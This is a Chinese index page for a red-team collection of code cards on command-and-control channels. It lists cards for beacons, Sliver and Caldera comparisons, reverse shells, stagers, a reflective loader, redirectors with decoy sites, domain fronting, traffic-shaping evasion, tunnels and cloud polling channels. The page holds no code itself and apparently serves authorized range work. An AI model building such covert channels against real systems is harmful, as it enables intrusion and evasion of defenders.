# 控制通道与远程任务代码卡

本页是「网络流量 / 控制通道与远程任务」的代码卡目录与导航，覆盖 [RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md) 第一节与第五至九节：R-C2X-01–13、52–275，共 237 张卡，分布在 `beacon/`、`sliver/`、`caldera/`、`channel/`、`redirector/`、`profile/`、`transport/`、`framework/`、`server/`、`重定向器/`、`隧道/`、`代理链/`、`cloud/`、`implant/`。规划中的卡文件按下方各节计划路径落盘；编号只用于认领与交接，不写进文件名。

当前交付状态：已交付 237 张（R-C2X-01–13、52–275，表中路径为相对链接、状态为「已交付」），其余 0 张待交付。新卡交付时按「维护约定」将计划路径改为相对链接。

相邻代码卡根目录：[免杀与终端规避代码卡](../../../检测响应/免杀与终端规避/代码卡/README.md)、[Windows 端点攻防代码卡](../../../Windows/Windows端点攻防/代码卡/README.md)；相邻主题入口：[Windows 端点攻防](../../../Windows/Windows端点攻防/README.md)。

## 公共约定与契约文档

- [项目文档/代码卡组装/公共约定.md](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、配置注入、日志与错误码；本页各卡以此为公共前提。
- [协议与帧格式约定.md](协议与帧格式约定.md)（R-C2X-D03）：自研客户端与服务端共用的任务信封与帧格式。
- [server/API契约.md](server/API契约.md)（R-C2X-D04）：自研服务端的 `/register`、`/poll`、`/result` 等接口字段与响应。
- 配套文档：框架对照 [Sliver 源码对照与部署](sliver/源码对照与部署.md)（D05）、[Caldera/Stockpile 部署与 contact 对照](caldera/部署与contact对照.md)（D06）；组装配方 [最小 HTTP(S) C2 套件](../../../../项目文档/代码卡组装/最小HTTP-C2套件.md)（D08）、[Sliver 与 Caldera 本地套件](../../../../项目文档/代码卡组装/Sliver与Caldera本地套件.md)（D09）。

表中「依赖」列只列除公共约定 D02 以外的额外前置文档或前置卡；仅需 D02 的写「无」。`D03`/`D04` 分别指上列协议契约与 API 契约，`D05`/`D06` 指 Sliver/Caldera 对照文档。

## `beacon/`（R-C2X-01–02）

**目录用途**：最小 HTTP(S) 信标客户端：WinHTTP 轮询与 WinINet HTTPS 会话封装。

**依赖顺序**：先读 D02–D04；01 为自研 HTTP 轮询基线，与 `server/` 的 95 配对；02 用于 HTTPS/WinINet 会话对照。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-01 | HTTP beacon 轮询（WinHTTP）<br>[beacon/HTTP轮询WinHTTP.md](beacon/HTTP轮询WinHTTP.md) | 用 WinHTTP GET 拉取任务、POST 回传结果并按 interval±jitter 休眠重连的 HTTP beacon 骨架 | D03、D04 | 已交付 |
| R-C2X-02 | HTTPS beacon 与会话封装（WinINet）<br>[beacon/HTTPS会话WinINet.md](beacon/HTTPS会话WinINet.md) | 用 WinINet 建立 HTTPS 会话、发送请求并读取响应，说明默认证书校验与靶场关闭校验条件 | D03 | 已交付 |

## `sliver/`（R-C2X-03–04、75–80）

**目录用途**：Sliver 框架源码对照：HTTP/DNS/mTLS/WireGuard、TCP stager、C2 Profile、流量编码器与 protobuf 信封。

**依赖顺序**：先读 D05 固定 Sliver 源码提交与隔离部署；03–04 是 HTTP/DNS 传输对照，75–77 是 mTLS/WireGuard/TCP stager 监听与会话，78–80 是配置、编码与信封字段。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-03 | Sliver HTTP C2 会话与信封编解码<br>[sliver/HTTP会话与信封.md](sliver/HTTP会话与信封.md) | 对照 Sliver http.go/envelope_reader/encoders 说明 HTTP 会话的信封读取、解密解压、protobuf 解包与响应写入 | D05 | 已交付 |
| R-C2X-04 | Sliver DNS C2 标签编码与分片<br>[sliver/DNS标签编码与分片.md](sliver/DNS标签编码与分片.md) | 对照 Sliver dns.go 说明任务/结果按 DNS 标签切分、FQDN 构造与按 seq 重组 | D05 | 已交付 |
| R-C2X-75 | Sliver mTLS C2 会话与证书<br>[sliver/mTLS会话与证书.md](sliver/mTLS会话与证书.md) | 对照 Sliver mtls.go 说明 TLS1.3 双向证书、MUX/1 前缀、yamux 多流与 74 字节签名信封读写 | D05 | 已交付 |
| R-C2X-76 | Sliver WireGuard C2 通道<br>[sliver/WireGuard通道.md](sliver/WireGuard通道.md) | 对照 Sliver wireguard.go 说明 NetTUN 设备、密钥交换监听与隧道内 yamux 信封收发 | D05 | 已交付 |
| R-C2X-77 | Sliver TCP stager 会话<br>[sliver/TCP分阶段载荷投递.md](sliver/TCP分阶段载荷投递.md) | 对照 Sliver tcp-stager.go 说明监听 accept 后写出 stage2 shellcode 并关闭的 TCP stager 流程 | D05 | 已交付 |
| R-C2X-78 | Sliver C2 Profile 配置块<br>[sliver/C2Profile配置块.md](sliver/C2Profile配置块.md) | 整理 Sliver c2profile 与 server.yaml 的 HTTP/DNS/mTLS 等配置键、生成 flag 及校验失败分支 | D05 | 已交付 |
| R-C2X-79 | Sliver 流量编码器与压缩<br>[sliver/流量编码器与压缩.md](sliver/流量编码器与压缩.md) | 对照 Sliver encoders.go 说明 base64/base58/base32/hex/gzip 等编码器、nonce 选择与 Wasm 编码器加载 | D05 | 已交付 |
| R-C2X-80 | Sliver Protobuf 信封与会话帧<br>[sliver/Protobuf信封与会话帧.md](sliver/Protobuf信封与会话帧.md) | 对照 Sliver proto 定义说明 Envelope、Beacon/Session 消息、DNSMessage 枚举及外层帧封装方式 | D05 | 已交付 |

## `caldera/`（R-C2X-05、81–88）

**目录用途**：Caldera contact 接触点对照，覆盖 HTTP/DNS/TCP/UDP/WebSocket/FTP/Gist/Slack/HTML 及心跳指令协议。

**依赖顺序**：先读 D06 固定 Caldera/Stockpile 版本与部署；05 为 HTTP/DNS contact 入口，88 可先读作心跳/指令字段总览，81–87 按传输逐卡对照。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-05 | Caldera HTTP/DNS 接触点服务<br>[caldera/HTTP接触点服务.md](caldera/HTTP接触点服务.md) | 对照 Caldera contact_http.py 与 contact_dns.py 说明 beacon 匹配 ability、指令下发与 run_contact 轮询 | D06 | 已交付 |
| R-C2X-81 | Caldera contact_tcp 接触点<br>[caldera/TCP接触点.md](caldera/TCP接触点.md) | 对照 Caldera contact_tcp.py 说明 TCP 行 JSON 握手、20 秒探活与指令/结果收发循环 | D06 | 已交付 |
| R-C2X-82 | Caldera contact_udp 接触点<br>[caldera/UDP接触点.md](caldera/UDP接触点.md) | 对照 Caldera contact_udp.py 说明 UDP 数据报携带 JSON beacon、beacon 标签匹配与可选 roger 回执 | D06 | 已交付 |
| R-C2X-83 | Caldera contact_websocket 接触点<br>[caldera/WebSocket接触点.md](caldera/WebSocket接触点.md) | 对照 Caldera contact_websocket.py 说明 WebSocket 服务启动、路径前缀匹配 handler 与最小客户端示例 | D06 | 已交付 |
| R-C2X-84 | Caldera contact_ftp 接触点<br>[caldera/FTP接触点.md](caldera/FTP接触点.md) | 对照 Caldera contact_ftp.py 说明 FTP 服务目录与 Alive/Response/Payload/Results 文件约定及心跳流程 | D06 | 已交付 |
| R-C2X-85 | Caldera contact_gist 接触点<br>[caldera/Gist接触点.md](caldera/Gist接触点.md) | 对照 Caldera contact_gist.py 说明 GitHub Gist 轮询、instructions/payloads 描述前缀与分片上传 | D06 | 已交付 |
| R-C2X-86 | Caldera contact_slack 接触点<br>[caldera/Slack接触点.md](caldera/Slack接触点.md) | 对照 Caldera contact_slack.py 说明 Slack conversations.history 轮询、chat.postMessage 下发与消息删除 | D06 | 已交付 |
| R-C2X-87 | Caldera contact_html 接触点<br>[caldera/HTML接触点.md](caldera/HTML接触点.md) | 对照 Caldera contact_html.py 说明 HTML 模板页面以 base64 JSON 往返心跳与指令的接触点 | D06 | 已交付 |
| R-C2X-88 | Caldera agent 心跳与指令协议<br>[caldera/Agent心跳与指令协议.md](caldera/Agent心跳与指令协议.md) | 对照 Caldera contact_svc/c_agent 说明 agent 首次注册、心跳取指令、结果回传与 sleep/jitter 计算 | D06 | 已交付 |

## `channel/`（R-C2X-06–10、12）

**目录用途**：通用通道骨架：TCP 反向 shell、命名管道、WebSocket、SaaS 轮询、Serverless 端点与 DNS/DoH 隧道客户端。

**依赖顺序**：D02–D04 后按通道选择；06–08 为本地/长连接基础通道，09–10 为云 API 轮询端点，12 依赖自建域或本地解析器；与 `transport/` 的 52–65 互补。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-06 | TCP 反向 shell 与监听骨架（WinSock2）<br>[channel/TCP反向Shell.md](channel/TCP反向Shell.md) | 用 WinSock2 connect 与三管道 CreateProcess 实现 TCP 反向 shell 的输入输出转发骨架 | 无 | 已交付 |
| R-C2X-07 | 命名管道 P2P 通信<br>[channel/命名管道P2P.md](channel/命名管道P2P.md) | 用 CreateNamedPipe/ConnectNamedPipe 与 CreateFile 客户端实现命名管道双向通信 | 无 | 已交付 |
| R-C2X-08 | WebSocket C2 收发<br>[channel/WebSocketC2.md](channel/WebSocketC2.md) | 用 WinHTTP WebSocket 完成升级、帧收发、心跳与断线重连的 C2 通道 | D03 | 已交付 |
| R-C2X-09 | 云 SaaS API 轮询通道<br>[channel/云SaaS轮询.md](channel/云SaaS轮询.md) | 轮询 GitHub Gist/Issues、Slack、S3、Notion 的 JSON 任务并回传结果，用 ETag 条件请求和抖动降特征 | 无 | 已交付 |
| R-C2X-10 | 云函数/Serverless C2 端点<br>[channel/云函数C2.md](channel/云函数C2.md) | 用 Lambda Function URL/API Gateway 或 Worker 提供 GET /poll 取任务与 POST /result 回传的轮询端点 | 无 | 已交付 |
| R-C2X-12 | DNS 与 DoH 隧道客户端骨架<br>[channel/DNS与DoH隧道.md](channel/DNS与DoH隧道.md) | 用 DnsQuery_A 查询子域 TXT/A 或用 WinHTTP 发 application/dns-message 的 DoH 隧道客户端，处理分片与超时重传 | 无 | 已交付 |

## `redirector/`（R-C2X-11）

**目录用途**：nginx 与 iptables 的入口过滤与转发配置。

**依赖顺序**：在 D02 与靶场网络/协议契约明确后使用；与 `重定向器/` 的 97–102、111–112 组合为完整过滤、诱饵回退与审计链。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-11 | 重定向器过滤与转发（nginx/iptables）<br>[redirector/nginx与iptables规则.md](redirector/nginx与iptables规则.md) | 用 nginx UA/SNI 匹配反向代理与 iptables DNAT/限速做 C2 过滤转发，未命中回退诱饵站 | 无 | 已交付 |

## `profile/`（R-C2X-13、89–91）

**目录用途**：Cobalt Strike Malleable C2 Profile 与 Stockpile ability/payload 配置卡。

**依赖顺序**：先读 D02；13 为最小 http-get/http-post 与 sleep/jitter 配置，89 依赖 D06 对照 Stockpile YAML，90–91 扩展 stage/注入/后渗透与 DNS/SMB/TCP/SSH 传输块；配置卡用 `c2lint` 等校验。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-13 | Malleable C2 Profile http-get/http-post<br>[profile/MalleableHTTP块.md](profile/MalleableHTTP块.md) | 给出 Cobalt Strike Malleable C2 的 http-get/http-post、sleep/jitter/useragent 配置块并用 c2lint 校验 | 无 | 已交付 |
| R-C2X-89 | Stockpile ability YAML 与 payload 配置<br>[profile/Ability与payload配置.md](profile/Ability与payload配置.md) | 给出 Stockpile/Caldera ability YAML 的必填键、platforms 下 command/cleanup 块、变量替换与最小示例 | D06 | 已交付 |
| R-C2X-90 | Cobalt Strike Malleable C2 的注入与后渗透块<br>[profile/Malleable注入与后渗透块.md](profile/Malleable注入与后渗透块.md) | 给出 Malleable C2 的 stage、process-inject、post-ex 与 http-stager 配置骨架和 c2lint 校验 | 无 | 已交付 |
| R-C2X-91 | Cobalt Strike Malleable C2 的传输块<br>[profile/Malleable传输块.md](profile/Malleable传输块.md) | 给出 Malleable C2 的 dns-beacon、smb-beacon、TCP/SSH 监听与 http-config 传输块骨架及校验 | 无 | 已交付 |

## `transport/`（R-C2X-52–74）

**目录用途**：传输协议与通道扩展：HTTP/1.1、HTTP/2、QUIC、长轮询、头/Cookie 隐写、自签 CA、mTLS、gRPC、WebSocket 服务端、DNS 权威、DoT、ICMP、SMB 命名管道、UDP、域前置、代理认证、出站回退、stager、加密帧、填充与 jitter、SOCKS5 客户端、TLS 指纹。

**依赖顺序**：先读 D02–D04；52 是原始 HTTP/1.1 基线，53–60 为 HTTP 族与帧格式，61–65 为 DNS/ICMP/SMB/UDP 传输，66–68 为域前置、代理与回退，69–72 为 stager、加密帧与流量整形，73–74 为代理链与 TLS 指纹；需要服务端时与 `server/` 95–96 组合。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-52 | 基于 WinSock 的原始 HTTP/1.1 beacon<br>[transport/原始HTTP11_beacon.md](transport/原始HTTP11_beacon.md) | 用 WinSock 原始套接字实现 HTTP/1.1 GET/POST、Content-Length/chunked 解析与指数退避重连 | D03、D04 | 已交付 |
| R-C2X-53 | HTTP/2 beacon<br>[transport/HTTP2_WinHTTP.md](transport/HTTP2_WinHTTP.md) | 用 WinHTTP 启用 HTTP/2、校验响应版本为 HTTP/2.0 并在不支持时降级 HTTP/1.1 的 beacon | D03、D04 | 已交付 |
| R-C2X-54 | HTTP/3/QUIC beacon 骨架<br>[transport/QUIC_MsQuic骨架.md](transport/QUIC_MsQuic骨架.md) | 用 MsQuic 或 quic-go 建立 QUIC/HTTP/3 连接并按回调收发请求、失败指数退避的 beacon 骨架 | D03 | 已交付 |
| R-C2X-55 | 长轮询与分块流式下行通道<br>[transport/长轮询分块下行.md](transport/长轮询分块下行.md) | WinHTTP 长轮询客户端按行切 JSON 帧、逐帧 ACK，Go 服务端用 Flusher 流式下行并处理 204/超时 | D03、D04 | 已交付 |
| R-C2X-56 | HTTP 头与 Cookie 隐写任务通道<br>[transport/头部Cookie隐写通道.md](transport/头部Cookie隐写通道.md) | 把任务与结果分片编码进 Cookie、自定义头和 ETag/If-None-Match 往返的 HTTP 头隐写通道 | D03、D04 | 已交付 |
| R-C2X-57 | 自签测试 CA 与证书校验覆盖<br>[transport/自签测试CA与校验.md](transport/自签测试CA与校验.md) | 用自签测试根 CA 签发服务端证书，演示导入 Root 的严格校验或靶场安全标志覆盖及链校验 API | 无 | 已交付 |
| R-C2X-58 | mTLS 双向证书 C2 通道<br>[transport/mTLS双向证书通道.md](transport/mTLS双向证书通道.md) | Go 服务端要求客户端证书并按指纹白名单校验，WinHTTP 客户端从当前用户 MY 存储选取客户端证书完成 mTLS 握手 | 无 | 已交付 |
| R-C2X-59 | gRPC 双向流 C2 骨架<br>[transport/gRPC双向流骨架.md](transport/gRPC双向流骨架.md) | 用 protobuf 定义 Frame 与双向流 RPC，Go gRPC 服务端和客户端收发 TASK/RESULT/PING 并处理重连 | 无 | 已交付 |
| R-C2X-60 | WebSocket C2 服务端与子协议帧<br>[transport/WebSocket服务端与子协议.md](transport/WebSocket服务端与子协议.md) | Go gorilla/websocket 服务端协商子协议、按二进制帧头读写、Ping/Pong 心跳与超时关闭，与 08 客户端配对 | D03 | 已交付 |
| R-C2X-61 | DNS 权威服务端与 TXT/A 记录编解码<br>[transport/DNS权威服务端编解码.md](transport/DNS权威服务端编解码.md) | Go miekg/dns 权威服务端用 TXT/A 记录承载任务与结果的分片编解码，处理 TCP 回退、TTL 与 NXDOMAIN | D03、D04 | 已交付 |
| R-C2X-62 | DoT（DNS over TLS）客户端通道<br>[transport/DoT客户端通道.md](transport/DoT客户端通道.md) | Go/Schannel 连接 DoT 853，以 2 字节长度前缀收发 DNS 查询并在握手失败时记录原因回退普通 DNS | D03 | 已交付 |
| R-C2X-63 | ICMP Echo 载荷隧道<br>[transport/ICMP_Echo载荷隧道.md](transport/ICMP_Echo载荷隧道.md) | 用 IcmpSendEcho 与 Go x/net/icmp 在 ICMP Echo 数据区封装带 magic/seq/CRC32 的任务帧并处理重传 | D03 | 已交付 |
| R-C2X-64 | SMB 命名管道远程通道<br>[transport/SMB命名管道远程通道.md](transport/SMB命名管道远程通道.md) | 用 CreateFileW/CreateNamedPipeW 经 SMB 命名管道传输带长度前缀的帧，并以安全描述符和 SID 白名单限制客户端 | D03 | 已交付 |
| R-C2X-65 | UDP beacon 与重传/去重层<br>[transport/UDP_beacon重传去重.md](transport/UDP_beacon重传去重.md) | WinSock/Go UDP 实现含 session/seq/ack/CRC 的帧头、发送窗口、RTO 重传、位图去重与分片重组 | D03 | 已交付 |
| R-C2X-66 | Host 与 SNI 分离的域前置客户端<br>[transport/域前置Host与SNI分离.md](transport/域前置Host与SNI分离.md) | WinHTTP 连接前置域（SNI/证书）并在请求头写源站 Host，核对状态码并在前置不可用时停止重试的域前置客户端 | D03、D04 | 已交付 |
| R-C2X-67 | WinHTTP 系统代理与代理认证链<br>[transport/WinHTTP系统代理认证链.md](transport/WinHTTP系统代理认证链.md) | 通过 WinHTTP 读取 IE/PAC 代理配置，处理 407 认证协商与重试的代理链客户端 | 无 | 已交付 |
| R-C2X-68 | 出站连通性探测与多通道回退阶梯<br>[transport/出站探测多通道回退.md](transport/出站探测多通道回退.md) | 按 ICMP/DNS/TCP 443/80/代理/DNS TXT/ICMP 顺序探测出站并维护回退与回切优先级 | 无 | 已交付 |
| R-C2X-69 | HTTP 分阶段 stager<br>[transport/HTTP分阶段stager.md](transport/HTTP分阶段stager.md) | WinHTTP 下载 stage2、限制大小并用 SHA-256 校验后落盘交给执行单元，失败按重试次数丢弃重拉 | 无 | 已交付 |
| R-C2X-70 | TCP 与 DNS stager 拉取阶段<br>[transport/TCP与DNS_stager拉取.md](transport/TCP与DNS_stager拉取.md) | 优先经 TCP 长度+CRC32 拉取 stage2，失败回退 DNS TXT 分片重组的 stager 客户端与服务端 | D03 | 已交付 |
| R-C2X-71 | 传输层加密帧与完整性校验<br>[transport/加密帧与完整性校验.md](transport/加密帧与完整性校验.md) | 用 HKDF-SHA256 派生双向密钥、AES-GCM/ChaCha20-Poly1305 AEAD 封装帧并做防重放窗口校验 | D03 | 已交付 |
| R-C2X-72 | 流量填充、jitter 与心跳归一化<br>[transport/流量填充与心跳归一化.md](transport/流量填充与心跳归一化.md) | 用随机填充对齐包长档位、BCryptGenRandom 抖动与空闲心跳归一化流量特征并输出统计计数 | D03 | 已交付 |
| R-C2X-73 | SOCKS5 CONNECT 客户端通道<br>[transport/SOCKS5_CONNECT客户端.md](transport/SOCKS5_CONNECT客户端.md) | 实现 SOCKS5 无认证/用户名口令协商与域名 CONNECT，并在原套接字上承载 HTTP/1.1 或 TLS | D03、52 | 已交付 |
| R-C2X-74 | TLS 指纹与 ALPN/SNI 伪装配置<br>[transport/TLS指纹与ALPN_SNI配置.md](transport/TLS指纹与ALPN_SNI配置.md) | 用 Go crypto/tls 或 Schannel 配置套件、曲线、ALPN、SNI 并与 JA3/JA4 基线对照说明差距 | 无 | 已交付 |

## `framework/`（R-C2X-92–94）

**目录用途**：框架骨架与配置：UDRL 导出骨架、Mythic payload type/C2 profile 容器、Havoc teamserver 与 Demon 监听配置。

**依赖顺序**：D02 后按需选读；92 可配合反射加载链（28、39–42），93–94 为框架对照配置卡，需对照库内 `开源C2框架架构` 拆解与固定版本。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-92 | 自研 UDRL 导出骨架<br>[framework/UDRL导出骨架.md](framework/UDRL导出骨架.md) | 自写 DLL 导出 ReflectiveLoader，按 ImageBase 展开节区、处理重定位与导入后调用 DllMain 的 UDRL 骨架 | 无 | 已交付 |
| R-C2X-93 | Mythic payload type 与 C2 profile 容器配置<br>[framework/Mythic容器与profile.md](framework/Mythic容器与profile.md) | 整理 Mythic payload type 与 C2 profile 容器的 Dockerfile、Compose、RabbitMQ 与参数配置键 | 无 | 已交付 |
| R-C2X-94 | Havoc teamserver 与 Demon 监听配置<br>[framework/Havoc配置与监听.md](framework/Havoc配置与监听.md) | 对照 Havoc yaotl 与 teamserver 代码整理 Listeners/Demon 配置及 HTTP 路由/fake404 行为 | 无 | 已交付 |

## `server/`（R-C2X-95–96）

**目录用途**：自研 C2 服务端参考实现：HTTP API 服务端与 DNS/HTTP 混合服务端。

**依赖顺序**：先读 D03、D04；95 是最小 HTTP 服务端，与 01 配对；96 是 DNS/HTTP 混合服务端，与 04、61 配对，再与 `implant/` 模块和 145–146 联调。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-95 | 自研 HTTP C2 服务端<br>[server/自研HTTPC2服务端.md](server/自研HTTPC2服务端.md) | Go 实现 /register、/poll、/result、/task 的会话令牌校验、任务队列、结果记录与优雅退出 | D03、D04 | 已交付 |
| R-C2X-96 | 自研 DNS 与 HTTP 混合 C2 服务端<br>[server/自研DNS与HTTP混合C2服务端.md](server/自研DNS与HTTP混合C2服务端.md) | Go 实现 DNS A/AAAA/TXT 分片任务应答与 HTTP /result 回传的混合服务端，与 04/61 配对 | D03、D04、04、61 | 已交付 |

## `重定向器/`（R-C2X-97–102、111–112）

**目录用途**：反向代理、Serverless/边缘重定向器、CDN 域前置、诱饵静态站与访问日志脱敏配置。

**依赖顺序**：先读 D02；97–102 按 nginx stream、HAProxy、Caddy、Cloudflare Worker、AWS API Gateway/Lambda、CDN 自检选读，111 提供统一诱饵页，112 提供日志脱敏与轮转；与 11 及回源/客户端卡组合。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-97 | nginx stream ssl_preread SNI 分流与 TLS 透传配置<br>[重定向器/SNI分流与TLS透传.md](重定向器/SNI分流与TLS透传.md) | 用 nginx stream ssl_preread 按 SNI 将流量分流到 C2 或诱饵上游，不终止 TLS 透传 | 无 | 已交付 |
| R-C2X-98 | HAProxy ACL（UA/路径/SNI 过滤）转发与回退配置<br>[重定向器/HAProxy条件转发与回退.md](重定向器/HAProxy条件转发与回退.md) | HAProxy frontend 按 SNI/UA/路径/Host ACL 转发 C2，否则返回诱饵 404 的配置 | 无 | 已交付 |
| R-C2X-99 | Caddyfile 反向代理过滤与诱饵站配置<br>[重定向器/Caddy过滤与诱饵站.md](重定向器/Caddy过滤与诱饵站.md) | Caddyfile 按 UA/路径/SNI 匹配 reverse_proxy，其余返回诱饵页并输出 JSON 访问日志 | 无 | 已交付 |
| R-C2X-100 | Cloudflare Worker 重定向器（按 UA/路径过滤并回退诱饵页）<br>[重定向器/Worker重定向与诱饵回退.md](重定向器/Worker重定向与诱饵回退.md) | Cloudflare Worker 校验 Host/路径前缀/UA/方法后带 X-Origin-Key 回源，否则返回诱饵 404 | 无 | 已交付 |
| R-C2X-101 | AWS API Gateway/Lambda 重定向器（SAM 或 CloudFormation YAML）<br>[重定向器/APIGateway与Lambda重定向器.md](重定向器/APIGateway与Lambda重定向器.md) | SAM 定义 HTTP API 与 Python Lambda，校验令牌/路径/UA 后转发或返回诱饵 404 并记录精简日志 | 无 | 已交付 |
| R-C2X-102 | CDN 域前置回源配置与 Host/SNI 一致性检查（配置片段 + 自检命令）<br>[重定向器/CDN域前置回源与一致性自检.md](重定向器/CDN域前置回源与一致性自检.md) | 给出 CDN 回源/Host/SNI 配置片段与 openssl/curl 自检命令，确认仅白名单 Host 可取回源内容 | 无 | 已交付 |
| R-C2X-111 | 诱饵静态站与 404 回退配置<br>[重定向器/诱饵静态站与404回退.md](重定向器/诱饵静态站与404回退.md) | nginx 配置默认 443 服务器只提供自编诱饵静态页与 404 回退，限制方法和隐藏文件 | 无 | 已交付 |
| R-C2X-112 | 重定向器访问日志脱敏与审计配置<br>[重定向器/访问日志脱敏与审计.md](重定向器/访问日志脱敏与审计.md) | nginx map/log_format 只记录脱敏与白名单字段并配置 logrotate 与权限审计 | 无 | 已交付 |

## `隧道/`（R-C2X-103–107、110）

**目录用途**：frp、Cloudflare Tunnel、Chisel、ligolo-ng、反向 SSH 与 DNS/ICMP 备用隧道切换配置与脚本。

**依赖顺序**：D02 后按隧道工具选读 103–107，均需固定工具版本、自建测试 CA 与 systemd 单元校验；110 放在 12、63 的 DNS/ICMP 隧道部署之后验证切换与恢复。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-103 | frp 隧道配置（toml + systemd 单元）<br>[隧道/frp隧道与系统服务封装.md](隧道/frp隧道与系统服务封装.md) | 给出 frps/frpc TOML 的 token 认证、TLS 强制与代理转发配置及 systemd 单元模板 | 无 | 已交付 |
| R-C2X-104 | Cloudflare Tunnel 配置与访问策略<br>[隧道/CloudflareTunnel与访问策略.md](隧道/CloudflareTunnel与访问策略.md) | 给出 cloudflared ingress 按主机/路径转发与 Zero Trust Access Service Token 策略及校验命令 | 无 | 已交付 |
| R-C2X-105 | Chisel 服务端/客户端封装与认证配置<br>[隧道/Chisel封装与认证配置.md](隧道/Chisel封装与认证配置.md) | 给出 chisel 服务端/客户端系统服务封装、用户认证文件与 mTLS 参数配置 | 无 | 已交付 |
| R-C2X-106 | ligolo-ng 代理证书与配置<br>[隧道/ligolo-ng证书与代理配置.md](隧道/ligolo-ng证书与代理配置.md) | 用 OpenSSL 生成代理证书并按 ligolo-proxy/agent 参数配置监听、API 与 TUN 隧道 | 无 | 已交付 |
| R-C2X-107 | 反向 SSH 隧道与自动重连脚本<br>[隧道/反向SSH隧道与重连脚本.md](隧道/反向SSH隧道与重连脚本.md) | Bash/SSH 以远程端口转发建立反向隧道，按 exit code 判断并指数退避加抖动重连 | 无 | 已交付 |
| R-C2X-110 | DNS/ICMP 备用隧道切换脚本<br>[隧道/DNS与ICMP备用隧道切换脚本.md](隧道/DNS与ICMP备用隧道切换脚本.md) | Bash 守护脚本按健康探测结果在 systemd 管理的 DNS 与 ICMP 隧道单元间切换并记录状态 | 12、63 | 已交付 |

## `代理链/`（R-C2X-108–109）

**目录用途**：SOCKS5 中继服务实现与 OpenSSH 多跳端口转发配置。

**依赖顺序**：D02 后使用；108 为独立 Go SOCKS5 中继，109 为 OpenSSH ProxyJump 多跳配置，可接在 73 客户端之后验证链路。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-108 | SOCKS5 中继服务实现（Go 或 C++：握手、认证、CONNECT、转发）<br>[代理链/SOCKS5中继握手与转发.md](代理链/SOCKS5中继握手与转发.md) | Go 单文件实现 SOCKS5 用户名口令认证、CONNECT 白名单校验与双向 io.Copy 中继 | 无 | 已交付 |
| R-C2X-109 | 多跳端口转发链配置脚本<br>[代理链/多跳端口转发链脚本.md](代理链/多跳端口转发链脚本.md) | OpenSSH ProxyJump 多跳配置与启动脚本，实现经跳板链路的本地端口转发与健康检查 | 无 | 已交付 |

## `cloud/`（R-C2X-113–128）

**目录用途**：云、SaaS 与协作平台轮询通道：Telegram、Discord、Graph、GitHub、Slack、Notion、Dropbox、AWS S3/SQS、Azure Blob/Queue、GCP GCS/PubSub、Cloudflare Worker KV/D1、Lambda Function URL、MQTT、Redis、预签名分块通道及令牌审计脚本。

**依赖顺序**：先读 D02；113–127 各通道独立，使用前按各卡「前提与占位符」准备授权测试账号/租户、最小权限令牌与审计日志；128 为离线令牌权限/配额检查脚本，可在部署各通道前后复用；与 09–10 的通用轮询骨架互补。

| 编号 | 卡名与计划/实际相对路径 | 一句话用途 | 依赖 | 状态 |
| --- | --- | --- | --- | --- |
| R-C2X-113 | Telegram Bot API 轮询通道（getUpdates/sendMessage，令牌占位）<br>[cloud/TelegramBot轮询通道.md](cloud/TelegramBot轮询通道.md) | 用 Telegram Bot API getUpdates 长轮询与 sendMessage 回传，限制 chat/用户与任务前缀并管理 offset | 无 | 已交付 |
| R-C2X-114 | Discord Webhook/Bot 网关通道<br>[cloud/Discord网关与Webhook通道.md](cloud/Discord网关与Webhook通道.md) | 通过 Discord Bot 网关 WSS 收消息、REST 回复并用 Resume 重连，或 Webhook 回传结果 | 无 | 已交付 |
| R-C2X-115 | Microsoft Graph 邮件/OneDrive 轮询通道（测试租户应用注册与最小权限）<br>[cloud/Graph邮件与OneDrive轮询.md](cloud/Graph邮件与OneDrive轮询.md) | 用 Graph 客户端凭据令牌轮询邮件/OneDrive delta 或 children 下载任务并回写结果 | 无 | 已交付 |
| R-C2X-116 | GitHub Issues/Gist/Actions 轮询通道（自建测试仓库、ETag、最小权限）<br>[cloud/GitHub议题Gist与Actions轮询.md](cloud/GitHub议题Gist与Actions轮询.md) | 轮询 GitHub Issues/Gist/Actions 的测试仓库任务并用 ETag、条件和速率限制处理回传结果 | 无 | 已交付 |
| R-C2X-117 | Slack Web API 频道轮询与回复通道<br>[cloud/Slack频道轮询与回复.md](cloud/Slack频道轮询与回复.md) | 用 conversations.history 轮询测试频道消息并以 chat.postMessage 线程回复，处理 Slack 错误码 | 无 | 已交付 |
| R-C2X-118 | Notion API 页面/数据库轮询通道<br>[cloud/Notion数据库页面轮询.md](cloud/Notion数据库页面轮询.md) | 查询 Notion 测试数据库或页面块获取任务并更新状态、追加结果块，控制速率与游标 | 无 | 已交付 |
| R-C2X-119 | Dropbox 文件轮询通道<br>[cloud/Dropbox文件轮询通道.md](cloud/Dropbox文件轮询通道.md) | 用 Dropbox OAuth 刷新令牌轮询指定目录、下载任务、上传结果并移动归档，维护 cursor | 无 | 已交付 |
